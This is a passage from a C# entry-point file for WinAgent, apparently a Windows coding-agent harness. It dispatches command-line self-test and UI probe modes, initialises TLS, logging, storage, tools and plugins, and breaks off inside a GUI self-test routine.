using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Text.Json;
using System.Text.Json.Nodes;
using System.Threading;
using System.Threading.Tasks;
using WinAgent.Core.Agent;
using WinAgent.Core.Services;
using WinAgent.Core.Tools;
using MEAI = Microsoft.Extensions.AI;

namespace WinAgent
{
    /// <summary>
    /// WinAgent 入口：纯代码 agent harness（WinAgent.Core 复用，无 Excel/VSTO）。
    /// ZCode 式单窗口主界面（MainWindow：左历史会话栏 + 主区聊天 + 底部输入栏）；
    /// 设置/模型编辑整套 UI 自 旧插件工程 移植（UI/Wpf + Services/Lang）。
    /// </summary>
    internal static class Program
    {
        internal static HarnessConfig Config;
        internal static string DataDir;

        [STAThread]
        private static void Main(string[] args)
        {
            // --pty-agent：Win7 回退终端代理（独立隐藏控制台抓屏 → stdout 帧）。
            // 必须最先返回：该进程只做管道服务，不初始化配置/UI。
            if (args.Length > 0 && args[0] == "--pty-agent")
            {
                Environment.Exit(WinAgent.UI.Terminal.ConsolePtyAgent.Run(args));
                return;
            }
            // --guitest：开真实主窗，走同一条 发送→AgentLoop→落库 + 打开设置 路径（部署后可视化自检）
            if (args.Length > 0 && args[0] == "--guitest")
            {
                RunGuiTest();
                return;
            }
            // --snap <outPng> [conversationTitle]：开真实主窗加载会话，进程内 RenderTargetBitmap
            // 整窗自绘存盘（TEMP-DEBUG 遮挡排查用——本开发会话无桌面像素，PrintWindow 不可靠；
            // WinForms 承载区在自绘中呈空洞，恰好暴露宿主与 WPF 内容的层叠几何）。
            if (args.Length > 0 && args[0] == "--snap")
            {
                RunSnap(args.Length > 1 ? args[1] : Path.Combine(Path.GetTempPath(), "winagent-snap.png"),
                    args.Length > 2 ? args[2] : null,
                    args.Length > 3 ? args[3] : null,
                    args.Length > 4 && double.TryParse(args[4], out var up) ? up : 0);
                return;
            }
            // --sidebartest <outFile>：侧栏折叠/展开回归自检（开真实主窗、驱动真实 SelectionChanged
            // 链路，不调 LLM）——覆盖「点文件夹折叠/展开」「默认 8 条 + 展开更多...」「收起」全链路。
            if (args.Length > 0 && args[0] == "--sidebartest")
            {
                RunSidebarTest(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-sidebartest.txt"));
                return;
            }
            // --memprobe <convId> <outFile>：消息列表虚拟化内存度量（P0 验收，不调 LLM）——
            // 开真实主窗、程序化载入指定会话、分阶段（基线/载入/滚全程/合成流式）强制 GC 后
            // dump（views/msgs/滚动/内存），报告落盘供外部采样脚本（tools/dev/virt-memprobe.ps1）
            // 按 marker 时间戳对齐取数（docs/plans/2026-10-08-msg-list-virtualization-p0.md §度量协议）。
            if (args.Length > 0 && args[0] == "--memprobe")
            {
                RunMemProbe(
                    args.Length > 1 && long.TryParse(args[1], out var probeConvId) ? probeConvId : 229,
                    args.Length > 2 ? args[2]
                        : Path.Combine(Path.GetTempPath(), "winagent-memprobe.txt"));
                return;
            }
            // --capprobe <outFile>：窗口按钮 hover 直读自检（不调 LLM）——开真实主窗、SetCursorPos
            // 真悬停最小化/关闭钮、直读生效 Background/Foreground。断言：关闭钮 hover 红底
            // (#FFE81123)白字、最小化钮灰底（非透明）——「hover 变空白」修复（2026-10-07）常备门。
            if (args.Length > 0 && args[0] == "--capprobe")
            {
                RunCapProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-capprobe.txt"));
                return;
            }
            // --frameprobe <outFile> [pngDir]：整窗 1px 描边 + 工作区钳位端到端探针（2026-11-08
            // 用户裁定恢复可见框线）——断言描边存在/1px/不抢命中/亮暗随主题、窗口左缘像素可见、
            // 最大化隐藏、启动/缩放后位置钳回工作区（离屏探针窗不干预）；落亮暗整窗 PNG。
            if (args.Length > 0 && args[0] == "--frameprobe")
            {
                RunFrameProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-frameprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }
            // --splitterprobe <outFile>：右栏拖动后窗口按钮出窗复现探针（不调 LLM）——
            // 开真实主窗，模拟 GridSplitter 拖宽右栏（列0 固化 Pixel）后缩窗 + 窄窗公式宽
            // 开栏两路径，断言窗口按钮组右缘始终在窗内（2026-10-20「拖右栏后最小化/还原/
            // 关闭看不到」修复的常备门）。
            if (args.Length > 0 && args[0] == "--splitterprobe")
            {
                RunSplitterProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-splitterprobe.txt"));
                return;
            }
            // --termselprobe <outFile>：终端“选择/复制”端到端探针（不调 LLM）——开真窗口+终端页签，
            // 在 WindowsFormsHost 自绘画布上直投鼠标消息，断言拖选/双击选词/右键菜单/Ctrl+C 剪贴板。
            if (args.Length > 0 && args[0] == "--termselprobe")
            {
                RunTermSelProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-termselprobe.txt"));
                return;
            }

            // --plugpaneprobe <outFile>：插件页签容器端到端探针（2026-10-24，用户实测"SQL 页签
            // 没出现"回归）——轮询等 sql 插件登记进 SidePaneRegistry（需已启用），断言＋▾菜单
            // 与空态启动器**动态出现** SQL 入口（根因=菜单一次性枚举漏掉异步激活的插件）。
            if (args.Length > 0 && args[0] == "--plugpaneprobe")
            {
                RunPlugPaneProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-plugpaneprobe.txt"));
                return;
            }

            // --sidetabprobe <outFile> [pngDir]：右栏页签容器端到端探针（2026-11-06 用户需求：
            // ＋弹菜单选插件 / 同类型插件多开 / 页签头加宽）——断言空态启动器与菜单无
            // 「独立终端窗口」、点＋只弹菜单不开页签、同一多实例插件两次打开得两张独立页签
            // （标题编号/内容实例互不相同、关一张另一张存活）、页签头最小宽 ≥96；PNG 目检产物。
            if (args.Length > 0 && args[0] == "--sidetabprobe")
            {
                RunSideTabProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-sidetabprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }

            // --pluginlistprobe <outFile> [pngDir]：右栏「插件」页签端到端探针（2026-11-06 系统
            // 维护插件化）——进程内换临时 config（不读不写用户 %AppData%\WinAgent\config.json），
            // 断言：＋菜单含「插件」入口→开页签见 内置组「系统维护」行＋已装插件列表；拨开关停用 →
            // config 落 disabled＋工具表无 os_*＋run_command 描述剥句＋提示词无 os_* 策略行＋
            // win-* 技能隐＋派发门 [ERROR]；拨回启用 → 全部恢复。
            if (args.Length > 0 && args[0] == "--pluginlistprobe")
            {
                RunPluginListProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-pluginlistprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }

            // --sqlmultiprobe <outFile> [pngDir]：真实 SQL 插件多实例端到端探针（2026-11-06
            // 「货不对板」复核）——等插件登记后从 ＋ 菜单两次打开 SQL，断言两张独立页签/内容实例、
            // 页头宽度，并落整窗/标题行/菜单 PNG（目检实际交付 UI）。
            if (args.Length > 0 && args[0] == "--sqlmultiprobe")
            {
                RunSqlMultiProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-sqlmultiprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }

            // --sqlhistoryprobe <outFile> [pngDir]：SQL 左栏「执行历史」端到端探针（2026-11-06
            // 用户需求）——三件套备份归一（tabs/history/settings，Shutdown 会写真实 settings 且
            // 用户 treeCollapsed=true 会让断言全红）+ try/finally 全路径还原（不照抄 sqlmultiprobe
            // 的还原洞）。断言：分区位于树与设置页脚间/空态→注入（含 AI/失败/长 SQL）→列表刷新→
            // 回填编辑器→删除/清空落盘→500 帽 UI 侧→折叠态页脚钉底+落盘重开复原→暗色主题→
            // 双开跨面板同刷；PNG=亮/暗整窗。
            if (args.Length > 0 && args[0] == "--sqlhistoryprobe")
            {
                RunSqlHistoryProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-sqlhistoryprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }

            // --sqlassistprobe <outFile> [pngDir]：SQL 补全增强端到端探针（2026-11-07 F1-F7 方案
            // §5.2 A0-A8）——三件套（tabs/history/settings）备份归一 + try/finally 全还原（同
            // --sqlhistoryprobe）。走真实 SQL 面板 + 反射灌种子（目录/列/FK/行数/使用频度）：
            // A0 骨架、A1 FK JOIN、A2 历史排序、A3 悬停、A4 展开、A5 片段、A6 检查、
            // A7 AI 行内续写门控（唯一 AI 入口：关=零请求，开=懒创建+幽灵上屏，再关=销毁且不复活）、
            // A8 Tab 插入 \t + 自绘 4 空格视觉宽度（命中/上下键按视觉列）+ SQL 格式化三入口。
            if (args.Length > 0 && args[0] == "--sqlassistprobe")
            {
                RunSqlAssistProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-sqlassistprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }

            // --addtabprobe <outFile>：标题行「＋」真鼠标点击探针（2026-11-06 用户实录「点击+号
            // 按钮没有弹出插件菜单」）——真窗口+真 LEFTDOWN/UP 点＋，断言插件菜单弹出且含 SQL；
            // 合成 RaiseEvent 绕过 caption 拖拽，测不出 DragMove 吞掉 MouseLeftButtonUp 的现场。
            if (args.Length > 0 && args[0] == "--addtabprobe")
            {
                RunAddTabProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-addtabprobe.txt"));
                return;
            }

            // --layoutprobe <outFile>：标题栏栏位布局五键平铺端到端探针（2026-11-05 用户裁定
            // 下拉列表改全部显示在标题栏上）——断言五键挂窗口按钮组最前（最小化左方，枚举顺序）/
            // 逐键图标三块虚实=其组合且像素可见/五键逐个真点后三栏意图与列宽实变+选中位迁移。
            if (args.Length > 0 && args[0] == "--layoutprobe")
            {
                RunLayoutProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-layoutprobe.txt"),
                    args.Length > 2 ? args[2] : null);   // 第3参=PNG目检产物目录（可选）
                return;
            }
            // --flyoutprobe <outFile> [pngDir]：中+右栏 composer「左栏」入口与工作区/会话浮层
            // 端到端探针（2026-11-05 用户裁定新增）——断言入口显隐随栏位组合（左栏收起才出）、
            // 浮层几何（344 宽/窗内/悬于按钮上方）、Popup 内搜索框键盘焦点、↑↓导航、Esc/Enter、
            // 搜索过滤、点行打开、左栏展开后入口消失；PNG 目检产物。
            if (args.Length > 0 && args[0] == "--flyoutprobe")
            {
                RunFlyoutProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-flyoutprobe.txt"),
                    args.Length > 2 ? args[2] : null);
                return;
            }
            // --layoutpersistprobe <outFile>：分栏模式+各模式栏宽比例持久化探针（2026-11-04 用户需求：
            // 选了分栏模式并调过宽度，关掉再开要原样回来）——用临时 config 走真实 MainWindow
            // （persistLayout=true），断言各组合独立记忆回放 / 保存后 config 落盘值 / 恢复链还原
            // 模式与比例；不触碰用户 %AppData% 配置。
            if (args.Length > 0 && args[0] == "--layoutpersistprobe")
            {
                RunLayoutPersistProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-layoutpersistprobe.txt"));
                return;
            }
            // --termgitprobe <outFile> [rawFile]：终端里真敲 `git lg` 的屏幕模型取证（不调 LLM）——
            // 开真窗口+终端页签，等提示符后用终端键盘路径送 "git lg\r"，dump 画布/模型尺寸、
            // 备用屏、光标、回看与前 N 行文本，并把 ConPTY 原始字节流（转义可见）落盘。
            if (args.Length > 0 && args[0] == "--termgitprobe")
            {
                RunTermGitProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-termgitprobe.txt"),
                    args.Length > 2 ? args[2]
                    : Path.Combine(Path.GetTempPath(), "winagent-termgitprobe.raw.txt"));
                return;
            }
            // --termcoverprobe <outFile>：终端页签拖动后窗口按钮被 HWND 遮挡探针（不调 LLM）——
            // 开真终端页签，拖宽/拖窄右栏，枚举主窗全部子 HWND 屏幕矩形，断言无人覆盖标题
            // 按钮组（2026-10-20「拖右栏 resize 终端后三颗按钮被撑到后面看不到」取证口）。
            if (args.Length > 0 && args[0] == "--termcoverprobe")
            {
                RunTermCoverProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-termcoverprobe.txt"));
                return;
            }
            // --edgeresizeprobe <outFile>：窗口边框 resize 失灵取证（不调 LLM）——三路定位：
            // 边缘层结构 / 8 边缘点 WPF 命中+子 HWND airspace / 直调拖动数学体看 Width 实变，
            // 覆盖默认与只右栏两布局（2026-10-20 用户报「无法拖动程序边框 resize」取证口）。
            if (args.Length > 0 && args[0] == "--edgeresizeprobe")
            {
                RunEdgeResizeProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-edgeresizeprobe.txt"));
                return;
            }
            // --permtest <outFile>：权限卡模态自检（不调 LLM）——弹出真实权限卡，断言：
            // 无遮罩（覆盖层 Transparent）、输入区 Hidden 保留占位（HWND airspace 对策）、
            // 弹窗与输入框等宽且水平对齐（dW/dx）、底边与输入卡底边对齐（dy）、拒绝钮可见；
            // 再程序化点「拒绝」，断言层收起且输入区恢复（2026-10-04 权限卡层序修复的常备门）。
            if (args.Length > 0 && args[0] == "--permtest")
            {
                RunPermTest(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-permtest.txt"));
                return;
            }
            // --masktest <outFile>：设置遮罩卡顿修复自检（不调 LLM）——开真实主窗驱动
            // ShowSettingsMask/HideSettingsMask 与设置窗开关链，断言：显示遮罩时输入区
            // Hidden 保留占位（airspace 对策，非 Collapsed 扩跳）、聊天区高度不跳、遮罩
            // 收起后输入区恢复、未改配置关设置窗 = Closed 返回时遮罩已收 + ApplyTheme 零执行
            // （2026-10-08 遮罩显/隐卡顿修复的常备门）。
            if (args.Length > 0 && args[0] == "--masktest")
            {
                RunMaskTest(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-masktest.txt"));
                return;
            }
            // --cornerprobe <outFile>：输入卡四角换肤残留取证（不调 LLM）——暗黑起窗后走与
            // 设置窗显示模式同一条链（预设 ApplyTo + ConfigStore.Save → Saved → ApplyTheme）
            // 切明亮，GDI GetPixel 直读四角/卡心/卡上方像素并对照 winBg/hostBg/paneBg 刷子，
            // 定位圆角外残留暗色的绘制层（2026-10-11 用户反馈「切明亮后输入框四角仍暗黑」）。
            if (args.Length > 0 && args[0] == "--cornerprobe")
            {
                RunCornerProbe(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-cornerprobe.txt"));
                return;
            }
            // --prompttest <dir> [outFile]：只构建系统提示词并写文件（不开窗口、不调 LLM），
            // 自检环境探测段 / AGENTS.md·CLAUDE.md 注入（含 GBK 读取）/ 瘦身后的条款。
            if (args.Length > 0 && args[0] == "--prompttest")
            {
                var dir = args.Length > 1 ? args[1] : Environment.CurrentDirectory;
                var outFile = args.Length > 2 ? args[2]
                    : Path.Combine(Path.GetTempPath(), "winagent-prompt.txt");
                InitCommon();
                var promptText = CodingSystemPrompt.Build(dir, null, Config.Agent);   // 带上 SuppressEmoji 等开关的真实态
                File.WriteAllText(outFile, promptText, new System.Text.UTF8Encoding(true));
                AppLogger.Info($"[prompttest] {promptText.Length} chars -> {outFile}");
                Console.WriteLine($"[prompttest] {promptText.Length} chars -> {outFile}");
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(0);
            }
            // --langcheck <outFile>：语言回归自检（不开窗口、不调 LLM）——走主窗同一条
            // "配置 → Lang → 聊天外观 culture → 工具/思考卡片标题" 链路，把每个环节的结果落盘。
            // 2026-09-30 聊天面板恒英文事故（Lang 未初始化回退 en + 新产物没进 bin）的常备哨兵：
            // 只要 config.UICulture=zh-CN 而任一行不是中文，链路就又断了。
            if (args.Length > 0 && args[0] == "--langcheck")
            {
                var outFile = args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-langcheck.txt");
                Config = HarnessConfig.Load();
                // 工具标题已直读 ToolDisplayResolver 静态表（2026-10-05 真源统一，原注入已删）
                var culture = WinAgent.Services.Lang.SyncWithConfig();
                var appearance = WinAgent.ChatWpf.UI.ChatAppearanceFactory.Create(Config.Agent, culture, false);
                var report = new System.Text.StringBuilder();
                report.AppendLine("config.UICulture      = " + (Config.Agent.UICulture ?? "(null)"));
                report.AppendLine("Lang.CurrentCulture   = " + culture);
                report.AppendLine("appearance.UiCulture  = " + appearance.UiCulture);
                report.AppendLine("思考卡标题 (zh-CN)    = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveThinkingTitle("zh-CN"));
                report.AppendLine("思考卡标题 (en)       = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveThinkingTitle("en"));
                report.AppendLine("run_command (zh-CN)   = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("run_command", "zh-CN"));
                report.AppendLine("run_command (en)      = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("run_command", "en"));
                report.AppendLine("depute (zh-CN)       = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("depute_exploration", "zh-CN"));
                report.AppendLine("git_status (zh-CN)   = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("git_status", "zh-CN"));
                report.AppendLine("todo_write (zh-CN)   = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("todo_write", "zh-CN"));
                report.AppendLine("思考卡 @appearance    = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveThinkingTitle(appearance.UiCulture));
                report.AppendLine("工具卡 @appearance    = " + WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("run_command", appearance.UiCulture));
                File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true));
                Console.WriteLine(report.ToString());
                Environment.Exit(0);
            }
            // --run "<prompt>" [--project dir] [--mode ...] [--model id] [--out file] [--timeout sec] [--gbk]
            // 无头单轮运行（P1）：复用 RunSmoke 骨架 + 权限显式回调（auto=Allow/其余=Deny，
            // 修 AgentLoop null→Allow 默认）+ --mode 接线 PermissionEvaluator + [run] 会话标题。
            if (args.Length > 0 && args[0] == "--run")
            {
                RunHeadless(args.Skip(1).ToArray());
                return;
            }
            // --difftest <outFile>：checkpoint/LineDiff/围栏/DiffWindow 确定性自检（P0，不调 LLM、
            // 不依赖 MainWindow；夹具走临时目录，RootOverride 防污染真实 %AppData% 快照库）。
            if (args.Length > 0 && args[0] == "--difftest")
            {
                RunDiffTest(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-difftest.txt"));
                return;
            }
            // --selftest [outFile]：确定性自检（不调 LLM、不开窗、不依赖 MainWindow）——
            // 2026-10-06 客户机三缺陷修复的常备回归门：流式工具参数重复键容错（修复前此场景
            // 直接整轮崩溃）、todo 控制字符清洗、HarnessConfig 死路径会话内剔除、
            // PiAiChatClient SSE 注入回放（OpenAI + Anthropic 双协议）。部署到目标机后可复跑。
            if (args.Length > 0 && args[0] == "--selftest")
            {
                RunSelfTest(args.Length > 1 ? args[1]
                    : Path.Combine(Path.GetTempPath(), "winagent-selftest.txt"));
                return;
            }
            // --smoke [prompt]：无头自检（不开任何窗口）——初始化链路 + 一轮真实 LLM 对话，
            // 用于部署到目标机（Win7/2008R2）后验证 TLS/证书/模型配置是否打通。
            if (args.Length > 0 && args[0] == "--smoke")
            {
                var prompt = args.Length > 1 ? string.Join(" ", args.Skip(1)) : "请只回复四个字：冒烟成功";
                RunSmoke(prompt);
                return;
            }
            RunGui();
        }

        private static void InitCommon()
        {
            // Win7 / Server 2008 R2：SChannel 客户端默认不启 TLS1.2，而现代 LLM API 强制 TLS1.2+。
            // .NET 4.7+ 默认跟 OS 走，这里显式叠加 Tls12（Tls13 枚举仅 4.8 有，容错尝试）。
            try { System.Net.ServicePointManager.SecurityProtocol |= System.Net.SecurityProtocolType.Tls12; } catch { }
            try { System.Net.ServicePointManager.SecurityProtocol |= (System.Net.SecurityProtocolType)12288; } catch { }
            System.Net.ServicePointManager.DefaultConnectionLimit = 16;

            // WINAGENT_DATA_DIR 注缝（2026-10-12 设置页方案 P6）：门禁/fixture 用独立数据目录，
            // 不污染真实 %AppData%\WinAgent（缺省行为不变）。
            var dataDirOverride = Environment.GetEnvironmentVariable("WINAGENT_DATA_DIR");
            DataDir = string.IsNullOrWhiteSpace(dataDirOverride)
                ? Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinAgent")
                : Path.GetFullPath(dataDirOverride);
            try { Directory.CreateDirectory(Path.Combine(DataDir, "logs")); } catch { }

            // 与 WinAgent 插件完全隔离：独立日志 + 独立会话库
            AppLogger.UseCustomLogPath(Path.Combine(DataDir, "logs", "app.log"));
            AppLogger.Info("[WinAgent] starting");

            // PiAiCs 观测缝接入（2026-10-06 流式参数污染溯源）：库内 JsonRepair 检测到需修复的
            // 异常字符（裸控制字符/非法转义）时落到 Debug 日志；污染流每个增量都会命中，做 5s 节流。
            {
                var lastDiag = DateTime.MinValue;
                PiAi.Utils.JsonRepair.DiagSink = msg =>
                {
                    var now = DateTime.Now;
                    if ((now - lastDiag).TotalSeconds < 5) return;
                    lastDiag = now;
                    AppLogger.Debug(msg);
                };
            }

            // 数据目录可写性自检（2026-09-30 事故）：被沙箱（DSH / Codex 等）标记过的目录会把它里面
            // 新生成的 exe 一并标成 Low 完整性，进程随之以低完整性运行、写不了中完整性的 %AppData%，
            // 表现为 app.log 一条不写 + 发消息时 SQLite 报 "unable to open database file"。
            // 这里提前探测并把修法说清楚，避免又是一次"莫名其妙的 JIT 调试对话框"。
            try
            {
                var probe = Path.Combine(DataDir, ".write-probe");
                File.WriteAllText(probe, "ok");
                File.Delete(probe);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[WinAgent] 数据目录不可写 {DataDir}: {ex.GetType().Name}: {ex.Message}");
                // 仅正常 GUI 启动时弹窗：自检模式（--smoke/--guitest/--snap/--prompttest/--langcheck）不打断。
                if (Environment.GetCommandLineArgs().Length <= 1)
                {
                    try
                    {
                        System.Windows.Forms.MessageBox.Show(
                            "数据目录不可写：\r\n" + DataDir +
                            "\r\n\r\n" + ex.GetType().Name + ": " + ex.Message +
                            "\r\n\r\n常见原因：本程序由沙箱（DSH / Codex 等）标记过的目录编译而来，" +
                            "exe 带上了 Low 完整性标签，进程因此写不了 %AppData%。\r\n\r\n" +
                            "修复（对 exe 执行一次，然后重启本程序）：\r\n" +
                            "  icacls \"<exe 完整路径>\" /setintegritylevel Medium\r\n\r\n" +
                            "现在仍可继续运行，但对话不会保存。",
                            "WinAgent：数据目录不可写",
                            System.Windows.Forms.MessageBoxButtons.OK,
                            System.Windows.Forms.MessageBoxIcon.Warning);
                    }
                    catch { }
                }
            }

            Config = HarnessConfig.Load();
            if (!Directory.Exists(Config.WorkingDir))
            {
                var staleDir = Config.WorkingDir;
                // 2026-10-06 客户机教训：死路径只做会话内回落，绝不落盘固化偶然 CWD
                //（从"运行"对话框启动时 CWD 可能是 C:\Windows\System32）。
                Config.WorkingDir = Environment.CurrentDirectory;
                AppLogger.Warn($"[WinAgent] 配置的 WorkingDir 不存在: {staleDir}；本次会话使用当前目录: {Config.WorkingDir}（不落盘）");
            }
            // 死路径项目同样只做会话内剔除（详见 HarnessConfig.DropMissingProjectsForSession）
            Config.DropMissingProjectsForSession();
            CodeTools.WorkingRoot = Config.WorkingDir;

            ConversationStore.UseDatabaseDirectory(DataDir);
            ConversationStore.Initialize();

            // 注册 harness 自有工具（fs_*/run_command）到派发表；schema 由 HarnessToolSet 闭集组装
            ToolDispatcher.RegisterAssembly(typeof(CodeTools).Assembly);
            ToolExecutionContext.Initialize(Config.Agent);
            // 子智能体闭集工厂：主线闭集减委派（深度守卫），不回落 Core 全量扫描
            WinAgent.Core.Agent.SubAgentRunner.SubToolSetFactory = HarnessToolSet.BuildSubToolSet;

            // 内置能力组门控钩子（2026-11-06 系统维护插件化）：Core 层不依赖插件层——经中性
            // 钩子接入 BuiltinPluginCatalog（AgentLoop 停用门/ToolDispatcher 兜底/SkillResolver
            // 安装源过滤）。GUI/headless（--prompttest/--smoke/--run）统一跟随 config 启停态。
            WinAgent.Core.Tools.ToolDispatcher.BuiltinToolGate =
                WinAgent.Core.Plugins.BuiltinPluginCatalog.IsToolBlocked;
            WinAgent.Core.Services.SkillResolver.BuiltinSkillHidden =
                WinAgent.Core.Plugins.BuiltinPluginCatalog.IsSkillHidden;

            // 插件加载（Phase 1 蓝图 §5.1，2026-10-07）：扫描 exe 同级 plugins/ 并激活已启用插件。
            // 任何加载问题只记录跳过，绝不抛出（§9 验收）；ChatClientFactory 侧另有惰性兜底。
            WinAgent.Core.Plugins.PluginLoader.Instance.LoadAll();

            // P0 写/读路径围栏：DataRoot 禁区（config.json/conversations.db/checkpoints）
            CodeTools.DataRoot = DataDir;
            // checkpoint LRU 惰性清理（后台，避免启动卡顿）
            System.Threading.Tasks.Task.Run(() => CheckpointStore.CleanupLazy());

            // 语言显式初始化：主窗启动链路没有任何 Lang.T() 调用（页签等骨架是硬编码中文），
            // 而构造函数 ApplyTheme 与 LoadConversation 都读 Lang.CurrentCulture——当时未初始化
            // 会一直回退 "en"，聊天宿主被套上英文 culture 的外观，实时工具卡流式时把标题固化成
            // 英文 "Running command"（渲染侧优先固化名，之后不自愈）（2026-09-30 用户反馈仍是英文）。
            // 现已双保险：Lang.CurrentCulture 自初始化 + Lang.SyncWithConfig 以 config.UICulture
            // 为唯一真源；这里保留一次显式初始化，尽早把字典读进内存。
            try { WinAgent.Services.Lang.Initialize(); }
            catch (Exception ex) { AppLogger.Warn($"[WinAgent] Lang.Initialize 失败: {ex.Message}"); }
        }

        /// <summary>
        /// 工具显示名（2026-10-05 真源统一）：fs_*/git_*/bg_* 等闭集工具的中英文标题已整体
        /// 迁入 ToolDisplayResolver 两张静态表（原 InjectToolDisplayNames 反射注入已删除——
        /// 映射表从 源工程 遗产转为本项目直改的唯一真源，消除双源口径漂移）。
        /// </summary>

        /// <summary>GUI 自检：主窗加载后真实发送一轮 + 打开设置窗，全部通过 exit 0。</summary>
        private static void RunGuiTest()
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[guitest] UI exception: {e.Exception}");
                e.Handled = true;
            };

            var main = new MainWindow(Config);
            int exit = 0;
            main.Loaded += async (s, e) =>
            {
                try
                {
                    // ── Diff/回滚 GUI 自检（P0 遗留项，确定性、不依赖模型，先于模型轮）──
                    var prep = main.GuiTestPrepareCheckpoint();
                    AppLogger.Info("[guitest] difffixture " + prep);
                    if (!prep.Contains("files=1")) { AppLogger.Info("[guitest] FAIL diff prepare"); exit = 10; }
                    else
                    {
                        var counts = main.GuiTestOpenDiff();
                        AppLogger.Info("[guitest] diffwin " + counts);
                        if (!counts.Contains("files=1") || !counts.Contains("added=2") || !counts.Contains("hunks=1"))
                        { AppLogger.Info("[guitest] FAIL diff window counts"); exit = 11; }
                        else if (!counts.Contains("free-open=true"))
                        { AppLogger.Info("[guitest] FAIL diff pane free auto-open"); exit = 15; }
                        else
                        {
                            var rb = main.GuiTestRollback();
                            AppLogger.Info("[guitest] rollback " + rb);
                            if (!rb.Contains("restored=1") || !rb.Contains("bytes-ok"))
                            { AppLogger.Info("[guitest] FAIL rollback"); exit = 12; }
                        }
                    }

                    // MCP 服务器 GUI 录入表单自检（无模态：纯校验三态 + 程序化保存链）
                    // 会话切换+面板复现（七轮排查）：开 diff 面板→切会话→读视觉状态数值
                    // ── 会话切换@窄宽渲染回归（十七轮根因修复后固化）：最大化 → 富会话 →
                    //    开 diff 面板（聊天列收窄）→ 切短会话 → 断言内容真实渲染（ext>50；
                    //    空壳态 ext≈每视图18px）。骨架优先的补建曾依赖单次 SizeChanged 且被
                    //    宽度相似守卫/重建风暴重入丢弃绞杀 → 空壳永固（用户"变空白"）。
                    main.GuiTestSetMaximized(true);
                    await System.Threading.Tasks.Task.Delay(900);
                    main.GuiTestPanePhaseA(null);
                    await System.Threading.Tasks.Task.Delay(1500);
                    WinAgent.DiffPane.TryOpenFree("回归", LineDiff.Compute("x", "y"), null);
                    await System.Threading.Tasks.Task.Delay(900);
                    main.GuiTestSessionSwitchWithPane();
                    await System.Threading.Tasks.Task.Delay(2200);
                    var narrowState = main.GuiTestPaneLayoutRead();
                    AppLogger.Info("[guitest] narrow-switch " + narrowState);
                    var mExt = System.Text.RegularExpressions.Regex.Match(narrowState, @"ext=(\-?\d+)");
                    int extVal = mExt.Success ? int.Parse(mExt.Groups[1].Value) : -1;
                    if (extVal < 50)
                    { AppLogger.Info("[guitest] FAIL narrow switch content collapsed"); exit = 16; }
                    main.GuiTestClosePane();
                    main.GuiTestSetMaximized(false);
                    await System.Threading.Tasks.Task.Delay(700);

                    var mcpGui = WinAgent.UI.McpServerDialog.GuiTestSelfCheck();
                    AppLogger.Info("[guitest] mcp-dialog " + mcpGui);
                    if (!mcpGui.StartsWith("ok")) { AppLogger.Info("[guitest] FAIL mcp dialog"); exit = 13; }

                    // ── 轨迹页摘要→详情联动回归（2026-10-04 修复固化）：右栏曾用纯
                    //    ItemsControl，其默认模板无 ScrollViewer——JumpTo 找不到滚动宿主
                    //    直接 return，联动静默失效且右栏不可滚。改 ListBox+Pixel 单位迭代
                    //    锚点后以本门禁钉住（合成异构高度步骤流，断言定位收敛 ≤2px）──
                    main.GuiTestShowTrace();
                    await System.Threading.Tasks.Task.Delay(700);   // 切页签+模板应用+首屏布局
